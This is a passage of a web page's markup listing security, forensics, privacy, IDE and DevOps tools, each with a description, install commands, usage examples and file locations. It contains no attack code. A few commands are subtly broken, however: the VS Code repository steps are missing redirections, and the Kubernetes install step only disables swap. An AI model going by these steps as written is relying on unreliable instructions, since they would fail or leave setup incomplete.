                            Default login: admin@admin.test (password: admin) — should be changed immediately. <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Web files: /var/www/MISP/ <br />
                            Configuration: /var/www/MISP/app/Config/ <br />
                            Logs: /var/www/MISP/app/tmp/logs/ <br />
                            Systemd service: /etc/systemd/system/misp-workers.service
                        </p>

                        <h3>TheHive</h3>
                        <p> <strong>Description:</strong> TheHive is a Security Incident Response Platform (SIRP) that enables teams to manage and investigate incidents collaboratively.  <br />
                            <strong>Official / project URL:</strong> <a href="https://strangebee.com/thehive/">https://strangebee.com/thehive/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> <br />
                            wget -qO - https://packages.strangebee.com/keys/thehive.gpg | sudo apt-key add -<br />
                            echo "deb https://deb.strangebee.com stable main" | sudo tee<br />
                            /etc/apt/sources.list.d/thehive.list<br />
                            sudo apt update<br />
                            sudo apt install thehive <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Web interface: Access via browser to manage cases, tasks, and observables. <br />
                            API: Submit or query incidents programmatically. <br />
                            Case management: Create and assign cases from alerts <br />
                            Cortex integration: Automate analysis of observables. <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary/application: /opt/thehive/ <br />
                            Configuration: /etc/thehive/application.conf <br />
                            Logs: /var/log/thehive/
                        </p>

                        <h3>Elastic Stack (Elasticsearch / Logstash / Kibana)</h3>
                        <p>
                            <strong>Description:</strong> A suite of tools for real-time search, analysis, and visualization of large data sets—commonly used for log and event management. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.elastic.co/elastic-stack">https://www.elastic.co/elastic-stack</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> <br />
                            # Elasticsearch  <br />
                            sudo apt install elasticsearch <br />
                            # Logstash <br />
                            sudo apt install logstash <br />
                            # Kibana <br />
                            sudo apt install kibana <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Elasticsearch test: curl -X GET 'http://localhost:9200/_cat/indices?v' <br />
                            Kibana dashboard: http://localhost:5601 <br />
                            Logstash pipeline: Configure .conf files to process data. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Elasticsearch config: /etc/elasticsearch/ <br />
                            Logstash config: /etc/logstash/ <br />
                            Kibana config: /etc/kibana/ <br />
                            Binaries: /usr/share/elasticsearch/
                        </p>

                        <h3>OpenCTI</h3>
                        <p>
                            <strong>Description:</strong> OpenCTI (Open Cyber Threat Intelligence) is a platform for managing, sharing, and visualizing cyber threat intelligence data. It integrates with MISP, MITRE ATT&CK, and other sources. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.opencti.io/">https://www.opencti.io/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong>  <br />
                            Docker: Recommended via docker-compose. <br />
                            Manual install: Possible via source packages, though more complex. <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Start containers: docker-compose up -d <br />
                            Web interface: Access via http://localhost:8080 <br />
                            Connectors: Import threat data from sources like MISP or MITRE ATT&CK. <br />
                            API: Automate CTI operations using GraphQL API. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Source files: /opt/opencti/ <br />
                            Config: Managed via .env or config/production.json <br />
                            Docker files: /opt/opencti/docker/
                        </p>
                    </div>

                    <div className="doc-section">

                        <h2>Digital Forensics & Memory / Disk</h2>
                        <h3>Autopsy</h3>
                        <p>
                            <strong>Description:</strong> A graphical user interface (GUI) for The Sleuth Kit and other digital forensics tools. It is used to analyze disk images, investigate what happened on a computer, and recover deleted files. It is an extensible, end-to-end platform with a module architecture. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.autopsy.com/">https://www.autopsy.com/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install autopsy <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Case Creation: In the GUI, create a new case and add a data source (disk image, local disk, or logical files). <br />
                            Analysis: Extracts and categorizes artifacts in a tree-like view. <br />
                            Module Integration: Supports modules like the Volatility Data Source Processor for memory analysis. <br />
                            Reporting: Generate reports in multiple formats such as HTML. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary/Application: Pre-installed on some distributions like Kali Linux. <br />
                            Case folders: /var/lib/autopsy/caseX/ or a user-defined directory.
                        </p>

                        <h3>The Sleuth Kit (TSK)</h3>
                        <p>
                            <strong>Description:</strong> A library and collection of command-line tools for investigating disk images. TSK analyzes volume and file system data to identify and recover evidence, including deleted or hidden files. It forms the command-line foundation for Autopsy. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.sleuthkit.org/sleuthkit/">https://www.sleuthkit.org/sleuthkit/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install sleuthkit <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            fls: List file and directory names in an image (including deleted files). <br />
                            istat: Display metadata details of an inode or MFT entry. <br />
                            icat: Extract a file using inode or metadata address. <br />
                            fsstat: Display file system details. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binaries: /usr/bin/ <br />
                            Man Pages: /usr/share/man/man1/
                        </p>

                        <h3>Volatility</h3>
                        <p>
                            <strong>Description:</strong> An open-source, Python-based memory forensics framework for analyzing RAM dumps. Supports Windows, Linux, and macOS memory images. <br />
                            <strong>Official / project URL:</strong> <a href="https://volatilityfoundation.org/">https://volatilityfoundation.org/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> pip3 install volatility3 <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            vol.py -f memory_dump.mem windows.pslist → List active processes. <br />
                            vol.py -f memory_dump.mem windows.netscan → Show network connections. <br />
                            vol.py -f memory_dump.mem windows.cmdline → Find recently executed commands. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/local/bin/volatility3 <br />
                            Modules: /usr/lib/python3/dist-packages/volatility3/
                        </p>

                        <h3>Guymager</h3>
                        <p>
                            <strong>Description:</strong> A Qt-based GUI forensic disk imager for Linux. It supports formats like EWF, AFF, and dd, offering high-speed imaging. <br />
                            <strong>Official / project URL:</strong> <a href="http://guymager.sourceforge.net/">http://guymager.sourceforge.net/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install guymager <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Start GUI: Run guymager as root. <br />
                            Create Image: Select drive → choose format → define destination → start. <br />
                            View Status: Real-time progress bar and logs. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/bin/guymager <br />
                            Config: /etc/guymager/guymager.cfg <br />
                            Man Page: /usr/share/man/man1/guymager.1.gz
                        </p>

                        <h3>Plaso (log2timeline)</h3>
                        <p>
                            <strong>Description:</strong> A Python-based forensic engine that generates super timelines from system logs, browser history, and other artifacts. <br />
                            <strong>Official / project URL:</strong> <a href="https://github.com/log2timeline/plaso">https://github.com/log2timeline/plaso</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install python3-plaso <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Create storage file: log2timeline.py --storage-file timeline.plaso <br />
                            Generate CSV: psort.py -o l2tcsv -w output.csv timeline.plaso <br />
                            Examine file: pinfo.py timeline.plaso <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binaries: /usr/bin/log2timeline.py <br />
                            Python modules: /usr/lib/python3/dist-packages/plaso/
                        </p>

                        <h3>Foremost</h3>
                        <p>
                            <strong>Description:</strong> A forensic recovery tool that uses file carving techniques to extract deleted or lost files from disks or images. <br />
                            <strong>Official / project URL:</strong> <a href="https://foremost.sourceforge.net/">https://foremost.sourceforge.net/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install foremost <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Recover PNG files: foremost -t png -i image.dd -o /output/ <br />
                            Recover multiple types: foremost -t "jpg,pdf,zip" -i image.dd <br />
                            Custom config: foremost -c /path/to/conf -i image.dd <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/bin/foremost <br />
                            Config: /etc/foremost.conf <br />
                            Man Page: /usr/share/man/man1/foremost.1.gz
                        </p>

                        <h3>Bulk Extractor</h3>
                        <p>
                            <strong>Description:</strong> A high-speed forensics tool that scans input sources (e.g., images, directories) to extract structured data like emails, credit card numbers, and URLs. <br />
                            <strong>Official / project URL:</strong> <a href="https://github.com/simsong/bulk_extractor">https://github.com/simsong/bulk_extractor</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install bulk-extractor <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Scan disk image: bulk_extractor -o /output/ input.dd <br />
                            View scanners: bulk_extractor -H <br />
                            Disable scanners: bulk_extractor -x accts -o /output/ input.dd <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/bin/bulk_extractor <br />
                            Libraries: /usr/lib/bulk_extractor <br />
                            Man page: /usr/share/man/man1/bulk_extractor.1.gz
                        </p>

                    </div>
                    <div className="doc-section">
                        <h2>Privacy / Crypto / Secure Storage</h2>

                        <h3>Tor Browser</h3>
                        <p><strong>Description:</strong> Tor Browser is a web browser that lets you browse the internet anonymously by routing your traffic through a volunteer-run network of relays. This encrypts your data and conceals your IP address, protecting your privacy from tracking and surveillance.  <br />
                            <strong>Official / project URL:</strong> <a href="https://www.torproject.org/">https://www.torproject.org/</a>  <br />
                            <strong>Install / source (non-GitHub):</strong>  <br />
                            # Add Tor Project repository and key <br />
                            <code>sudo apt update <br />
                                sudo apt install -y apt-transport-https curl <br />
                                curl https://deb.torproject.org/torproject.org/keys/archive-keyring.gpg | sudo gpg --dearmor -o /usr/share/keyrings/tor-archive-keyring.gpg  <br />
                                echo "deb [signed-by=/usr/share/keyrings/tor-archive-keyring.gpg] https://deb.torproject.org/torproject.org bookworm main" | sudo tee /etc/apt/sources.list.d/tor.list <br />
                                sudo apt update <br />
                                sudo apt install -y torbrowser-launcher <br />
                            </code>
                            <strong>Common usage / commands / examples:</strong>  <br />
                            Register application shortcut on Linux: <code>./start-tor-browser.desktop --register-app</code> <br />
                            Run the browser on Linux: .<code>/start-tor-browser.desktop</code> or by launching the registered desktop shortcut. <br />
                            Using authenticated onion services: Enter credentials in the browser prompt when accessing a protected <code>.onion</code> site. <br />
                            <strong>Typical location (Debian / package / installer): </strong> <br />
                            Extracted Directory: <code>~/tor-browser/</code> (if installed from the tarball) <br />
                            Binary: <code>~/tor-browser/Browser/start-tor-browser</code> (inside the extracted directory)   <br />
                            Flatpak installation: <code> ~/.local/share/flatpak/app/org.torproject.torbrowser-launcher/</code> <br />
                        </p>

                        <h3>OnionShare</h3>
                        <p><strong>Description:</strong> OnionShare is an open-source tool that uses the Tor network to securely and anonymously share files, host websites, and chat. It starts a local web server on your computer that is only accessible as a Tor onion service.<br />
                            <strong>Official / project URL:</strong> <a href="https://onionshare.org/">https://onionshare.org/</a><br />
                            <strong>Install / source (non-GitHub):</strong> Snap (Debian/Ubuntu): <code>sudo snap install onionshare</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Share files (GUI): Open the application, drag and drop files, and share the generated <code>.onion</code> address.<br />
                            Host an onion site: Use the graphical interface to set up an anonymous website.<br />
                            Chat anonymously: Start a chat server with a secure <code>.onion</code> address.<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Snap installation: <code>/snap/onionshare/</code><br />
                            Flatpak installation: <code>~/.local/share/flatpak/app/org.onionshare.OnionShare/</code><br />
                        </p>

                        <h3>VeraCrypt</h3>
                        <p><strong>Description:</strong> VeraCrypt is free, open-source software used for on-the-fly encryption to secure data on your computer. It can encrypt entire hard drives, partitions, or create a virtual encrypted disk within a file.<br />
                            <strong>Official / project URL:</strong> <a href="https://veracrypt.fr">https://veracrypt.fr</a><br />
                            <strong>Install / source (non-GitHub):</strong> <code>sudo apt install veracrypt</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Create a new volume via GUI: Run the application → Create Volume → follow wizard.<br />
                            Mount a volume via command line: <code>veracrypt /path/to/volume /path/to/mount_point</code><br />
                            Create a new volume via CLI: <code>veracrypt --text --create</code> (interactive setup)<br />
                            Dismount a volume: <code>veracrypt -d /path/to/mounted_point</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary: <code>/usr/bin/veracrypt</code><br />
                            Configuration: <code>$HOME/.veracrypt/</code><br />
                            Mounted volumes (default GUI mounts): <code>/media/veracrypt*</code><br />
                        </p>

                        <h3>KeePassXC</h3>
                        <p><strong>Description:</strong> KeePassXC is a free, open-source password manager that securely stores sensitive information in an encrypted, offline database. It helps manage unique, strong passwords using a single master passwords<br />
                            <strong>Official / project URL:</strong> <a href="https://keepassxc.org">https://keepassxc.org</a><br />
                            <strong>Install / source (non-GitHub):</strong> <br />
                            Debian/Ubuntu: <code>sudo apt install keepassxc</code> <br />
                            Snap: <code>sudo snap install keepassxc</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Graphical Interface: Create, open, and manage databases using the GUI.<br />
                            Command Line (CLI): <code>keepassxc-cli search path/to/database name</code><br />
                            Browser Integration: Use the KeePassXC-Browser extension.<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Executable: <code>/usr/bin/keepassxc</code> (symlink to binary in /usr/lib/keepassxc/)<br />
                            Configuration: <code>~/.config/keepassxc/keepassxc.ini</code><br />
                            Cache: <code>~/.cache/keepassxc/keepassxc.ini</code><br />
                            Shared data: <code>/usr/share/keepassxc/</code><br />
                            Database files: typically <code>.kdbx</code>, stored in user-defined locations (e.g., <code>~/Documents</code>).<br />
                        </p>

                        <h3>GnuPG (GPG)</h3>
                        <p><strong>Description:</strong> GnuPG (GNU Privacy Guard) is a command-line tool implementing the OpenPGP standard (RFC 4880). It enables users to encrypt, decrypt, and sign data securely using a web of trust key model.  <br />
                            <strong>Official / project URL:</strong> <a href="https://www.gnupg.org/">https://www.gnupg.org/</a>  <br />
                            <strong>Install / source (non-GitHub):</strong> <br />
                            Debian/Ubuntu: <code>sudo apt install gnupg2</code>  <br />
                            <strong>Common usage / commands / examples:</strong>  <br />
                            Generate key pair: <code>gpg --full-generate-key</code>  <br />
                            Encrypt a file: <code>gpg --encrypt --recipient user_id file.txt</code>  <br />
                            Decrypt a file: <code>gpg --decrypt file.txt.gpg</code>  <br />
                            Sign a file: <code>gpg --sign file.txt</code>  <br />
                            List keys: <code>gpg --list-keys</code>  <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary: <code>/usr/bin/gpg</code>  <br />
                            User home directory: <code>~/.gnupg/</code>  <br />
                            System configuration: <code>/etc/gnupg/</code>  <br />
                        </p>
                        <h3>Thunderbird (OpenPGP)</h3>
                        <p><strong>Description:</strong> Thunderbird is a free, open-source email, news, RSS, and chat client developed by the Mozilla Foundation.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.thunderbird.net">https://www.thunderbird.net</a><br />
                            <strong>Install / source (non-GitHub):</strong> <br />
                            Debian/Ubuntu: <code>sudo apt install thunderbird</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Create a new OpenPGP key pair: Account Settings → select your account → End-to-End Encryption → Add Key → Create a new OpenPGP key.<br />
                            Import an existing key: Account Settings → End-to-End Encryption → Add Key → Import an existing OpenPGP Key.<br />
                            Encrypt a message: Click the Security icon while composing an email.<br />
                            Digitally sign a message: Enable digital signature from the Security menu.<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary: <code>/usr/bin/thunderbird</code><br />
                            Man page: <code>/usr/share/man/man1/thunderbird.1.gz</code> <br />
                            Profile directory: <code>~/.thunderbird</code><br />
                        </p>

                        <h3>Electrum</h3>
                        <p><strong>Description:</strong> Electrum is a lightweight and secure Bitcoin wallet that allows users to store, send, and receive bitcoins easily.<br />
                            <strong>Official / project URL:</strong> <a href="https://electrum.org">https://electrum.org</a><br />
                            <strong>Install / source (non-GitHub):</strong> <code>sudo snap install electrum</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Create a new wallet: Run the application and follow the wizard to generate a new seed phrase. <br />
                            Send Bitcoin: Go to the "Send" tab, enter the recipient's address and amount, then click "Send". <br />
                            Receive Bitcoin: Go to the "Receive" tab to generate and display a receiving address. <br />
                            Use with a hardware wallet: Launch Electrum, select Use a hardware device during setup, and follow the prompts to connect your device  <br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary (pip user install): <code>$HOME/.local/bin/electrum</code><br />
                            Configuration & wallets: <code>$HOME/.electrum/</code><br />
                            AppImage executable: wherever downloaded (e.g., <code>~/Downloads/electrum-4.4.4-x86_64.AppImage</code>).<br />
                        </p>
                    </div>

                    <div className="doc-section">
                        <h2>Development / IDEs / Editors</h2>

                        <h3>Visual Studio Code (VS Code)</h3>
                        <p><strong>Description:</strong> Visual Studio Code (VS Code) is a lightweight yet powerful source code editor used for
                            writing, editing, and debugging code. It is a cross-platform tool developed by Microsoft that supports a vast array of programming languages and frameworks through a rich ecosystem of extensions.<br />
                            <strong>Official / project URL:</strong> <a href="https://code.visualstudio.com/">https://code.visualstudio.com/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            # Install dependencies <br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install -y wget gpg apt-transport-https</code><br />
                            # Add Microsoft GPG key and repository <br />
                            <code>wget -qO- https://packages.microsoft.com/keys/microsoft.asc | gpg --dearmor  packages.microsoft.gpg</code><br />
                            <code>sudo install -o root -g root -m 644 packages.microsoft.gpg /usr/share/keyrings/</code><br />
                            <code>sudo sh -c 'echo "deb [arch=amd64 signed-by=/usr/share/keyrings/packages.microsoft.gpg] https://packages.microsoft.com/repos/code stable main" /etc/apt/sources.list.d/vscode.list'</code><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install -y code</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Open a project/folder: <code>code .</code><br />
                            Compare two files: <code>code --diff &lt;file1&gt; &lt;file2&gt;</code><br />
                            Launch VS Code with all extensions disabled: <code>code --disable-extensions</code><br />
                            Open the Command Palette: Ctrl+Shift+P (Cmd+Shift+P on macOS)<br />
                            Install an extension: Open Extensions view (Ctrl+Shift+X), search, click "Install"<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Executable: <code>/usr/bin/code</code><br />
                            Application files: <code>/usr/share/code/</code><br />
                            User configuration and data: <code>~/.config/Code/</code><br />
                        </p>

                        <h3>PyCharm</h3>
                        <p><strong>Description:</strong> PyCharm is and IDE specifically designed for Python programming. It helps developers write, debug, and test code  efficiently with smart code analysis, integrated tools, and debugging features. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.jetbrains.com/pycharm/">https://www.jetbrains.com/pycharm/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo snap install pycharm-community --classic</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Create a new project: select New Project from welcome screen<br />
                            Run a script: green play button in gutter or Run menu<br />
                            Debug a script: set breakpoint (Ctrl+F8 or Cmd+F8), then Run &gt; Debug<br />
                            Install packages: built-in package manager (File &gt; Settings &gt; Project &gt; Python Interpreter)<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Manual Installation: <code>/opt/pycharm</code> or <code>/home/user/pycharm-community-edition-XXXX.X</code><br />
                            Snap Package: <code>/snap/pycharm-community/current</code><br />
                            Toolbox App: <code>~/.config/JetBrains/Toolbox/apps/</code><br />
                        </p>

                        <h3>Eclipse</h3>
                        <p><strong>Description:</strong> Eclipse is an IDE primarily for Java development but supports multiple languages via plugins. It offers coding, debugging, building, refactoring, and version control tools.<br />
                            <strong>Official / project URL:</strong> <a href="https://eclipseide.org/">https://eclipseide.org/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install snapd</code><br />
                            <code>sudo snap install --classic eclipse</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Create a new Java project: File &gt; New &gt; Java Project<br />
                            Build or run a project: Right-click file &gt; Run As<br />
                            Install a plugin: Help &gt; Eclipse Marketplace<br />
                            Switch workspace: File &gt; Switch Workspace<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Manual Installation: <code>/opt/eclipse</code> or <code>~/eclipse</code><br />
                            Snap Package: <code>/snap/eclipse/current/</code><br />
                            Workspace: <code>~/workspace</code> or <code>~/eclipse-workspace</code><br />
                        </p>

                        <h3>IntelliJ IDEA</h3>
                        <p><strong>Description:</strong> IntelliJ IDEA is a professional IDE for Java and Kotlin development with intelligent code completion, debugging, refactoring, and productivity tools. Available as Community (free) and Ultimate (paid) editions.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.jetbrains.com/idea/">https://www.jetbrains.com/idea/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt install snapd</code><br />
                            <code>sudo snap install intellij-idea-community --classic</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            New Project: File → New → Project<br />
                            Open Project: File → Open<br />
                            Configure SDKs: File → Project Structure (Ctrl+Alt+Shift+S)<br />
                            Navigation: Search Everywhere (Double Shift), Go to Class (Ctrl+N), Go to File (Ctrl+Shift+N)<br />
                            Editing: Intelligent refactoring, auto-imports, live templates<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Toolbox Install: <code>~/.local/share/JetBrains/Toolbox/apps/IDEA-C/ch-0/</code><br />
                            Manual tar.gz: <code>/opt/idea-IC-&lt;version&gt;/</code><br />
                            Snap Install: <code>/snap/intellij-idea-community/current/</code>
                        </p>

                        <h3>Geany</h3>
                        <p><strong>Description:</strong> Geany is a lightweight, cross-platform text editor with IDE-like features such as syntax highlighting, autocompletion, and embedded terminal support.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.geany.org">https://www.geany.org</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt install geany</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Start Geany: <code>geany</code><br />
                            Open multiple files: <code>geany file1.txt file2.c</code><br />
                            Open at line: <code>geany filename.ext:line:column</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Executable: <code>/usr/bin/geany</code><br />
                            System-wide config: <code>/usr/share/geany/</code><br />
                            User config: <code>~/.config/geany/</code>
                        </p>
                    </div>
                    <div className="doc-section">
                        <h2>DevOps / CI / Containers / IaC</h2>

                        <h3>Git</h3>
                        <p><strong>Description:</strong>Git is a version control system for tracking changes in code and files during software development.<br />
                            <strong>Official / project URL:</strong> <a href="https://git-scm.com">https://git-scm.com</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install git</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Initialize repo:<code> git init </code><br />
                            Clone repo:<code> git clone [url]</code><br />
                            Stage files:<code>  git add . or git add [file]</code><br />
                            Commit changes:<code>  git commit -m "[commit message]"</code><br />
                            Push changes:<code> git push origin [branch-name]</code><br />
                            Pull changes:<code> git pull</code><br />
                            Check status:<code>  git status</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary:   <code>/usr/bin/git</code><br />
                            System-wide config:    <code> /etc/gitconfig</code><br />
                            User config:   <code> ~/.gitconfig</code>
                        </p>


                        <h3>Jenkins</h3>
                        <p><strong>Description:</strong> Jenkins is an open-source automation server for CI/CD, helping automate building, testing, and deploying applications. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.jenkins.io">https://www.jenkins.io</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code> sudo apt install jenkins</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Start service:<code>  sudo systemctl start jenkins</code><br />
                            Web interface: <a href="http://localhost:8080">http://localhost:8080</a><br />
                            Create job/pipeline: via web interface<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Home directory: <code> /var/lib/jenkins</code><br />
                            Configuration files: stored within home directory</p>


                        <h3> Docker</h3>
                        <p><strong>Description:</strong>Docker packages software into containers to ensure consistency across environments.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.docker.com">https://www.docker.com</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt update</code><br />
                            <code> sudo apt install -y docker.io</code><br />
                            <code> sudo systemctl enable --now docker</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Pull image:<code> docker pull ubuntu </code><br />
                            Run container:<code>docker run -it ubuntu /bin/bash</code><br />
                            List running containers: <code>docker ps </code><br />
                            List all containers:<code> docker ps -a </code><br />
                            Build image:  <code> docker build -t my-image .</code><br />
                            Manage images: <code> docker images, docker rmi</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary:<code> /usr/bin/docker </code><br />
                            Config:  <code> /etc/docker/ </code></p>


                        <h3>Docker Compose</h3>
                        <p><strong>Description:</strong> Docker Compose defines and runs multi-container Docker applications via a YAML file.<br />
                            <strong>Official / project URL:</strong> <a href="https://docs.docker.com/compose/">https://docs.docker.com/compose/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt install -y docker-compose</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Start services: <code>docker compose up</code> <br />
                            Start in background: <code>docker compose up -d</code> <br />
                            Stop services: <code>docker compose down</code> <br />
                            View status: <code>docker compose ps</code> <br />
                            Execute one-off command: <code>docker compose exec [service] [command]</code> <br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Standalone binary: <code>/usr/local/bin/docker-compose</code><br />
                            Plugin: <code>/usr/libexec/docker/cli-plugins/docker-compose</code>
                        </p>

                        <h3>Podman</h3>
                        <p><strong>Description:</strong> Podman is a daemonless container engine for developing, managing, and running containers securely.<br />
                            <strong>Official / project URL:</strong> <a href="https://podman.io/">https://podman.io/</a><br />
                            <strong>Install / source (non-GitHub):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install podman</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Run container: <code>podman run -it ubuntu /bin/bash</code> <br />
                            List containers: <code>podman ps</code> <br />
                            Pull image: <code>podman pull alpine</code> <br />
                            Build image: <code>podman build -t my-image .</code> <br />
                            Create pod: <code>podman pod create --name my-pod</code> <br />
                            View system info: <code>podman info</code> <br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary: <code>/usr/bin/podman</code><br />
                            Storage: <code>~/.local/share/containers/</code></p>

                        <h3>Kubernetes</h3>
                        <p><strong>Description:</strong> Kubernetes automates deployment, scaling, and management of containerized applications.<br />
                            <strong>Official / project URL:</strong> <a href="https://kubernetes.io/">https://kubernetes.io/</a><br />
                            <strong>Install / source (Debian family):</strong><br />
                            # Turn off swap temporarily <br />
                            <code>sudo swapoff -a</code> <br />
                            # Comment out any swap entries in /etc/fstab to make the change permanent across reboots <br />
                            <code>sudo sed -i '/ swap / s/^/#/' /etc/fstab</code> <br />
                            <strong>Common usage / commands / examples:</strong><br />
                            List pods: <code>kubectl get pods</code> <br />
                            Apply config: <code>kubectl apply -f [file.yaml]</code> <br />
                            Describe pod: <code>kubectl describe pod [pod-name]</code> <br />
                            View logs: <code>kubectl logs [pod-name]</code> <br />
                            Monitor rollout: <code>kubectl rollout status deployment/[deployment-name]</code> <br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary: <code>/usr/bin/kubectl</code><br />
                            Config: <code>~/.kube/config</code><br />
                            Package sources: <code>/etc/apt/sources.list.d/kubernetes.list</code></p>

                        <h3>Ansible</h3>
                        <p><strong>Description:</strong> Ansible is an agentless IT automation tool for configuration management, deployment, and orchestration using YAML playbooks.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.ansible.com">https://www.ansible.com</a><br />
                            <strong>Install / source (Debian family / non-GitHub):</strong><br />
                            <code>sudo apt install ansible</code><br />
                            # or using pip<br />
                            <code>pip install ansible</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Test connectivity: <code>ansible all -m ping</code> <br />
                            Run playbook: <code>ansible-playbook [playbook.yml]</code> <br />
                            Encrypt file: <code>ansible-vault encrypt [file.yml]</code> <br />
                            Install role: <code>ansible-galaxy install [role-name]</code> <br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binaries: <code>/usr/bin/ansible</code>, <code>/usr/bin/ansible-playbook</code><br />
                            Configuration: <code>/etc/ansible/ansible.cfg</code><br />
                            Default inventory: <code>/etc/ansible/hosts</code></p>

                        <h3>Terraform</h3>
                        <p><strong>Description:</strong> Terraform is an IaC tool to define and manage cloud and on-prem resources using human-readable configuration files.<br />
                            <strong>Official / project URL:</strong> <a href="https://developer.hashicorp.com/terraform">https://developer.hashicorp.com/terraform</a><br />
                            <strong>Install / source (Debian family / non-GitHub):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install terraform</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Initialize: <code>terraform init</code> <br />
                            Show plan:<code>terraform plan</code> <br />
                            Apply changes: <code>terraform apply</code> <br />
                            Destroy resources: <code>terraform destroy</code> <br />
                            Validate config: <code>terraform validate</code> <br />
                            <strong>Example resource block:</strong><br />
                            <pre>  {`resource "aws_instance" "web" {  
        ami = "ami-0abcdef"
        instance_type = "t2.micro"
       }`} </pre>
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Binary: <code>/usr/bin/terraform</code><br />
                            Configuration files: project directories (.tf files)<br />
                            Plugins/dependencies: <code>.terraform/</code> folder<br />
                            State file: <code>terraform.tfstate</code> (local or remote backend)
                        </p>
                    </div>
                    <div className="doc-section">
                        <h2>Testing / QA / Automation</h2>

                        <h3>SonarQube</h3>
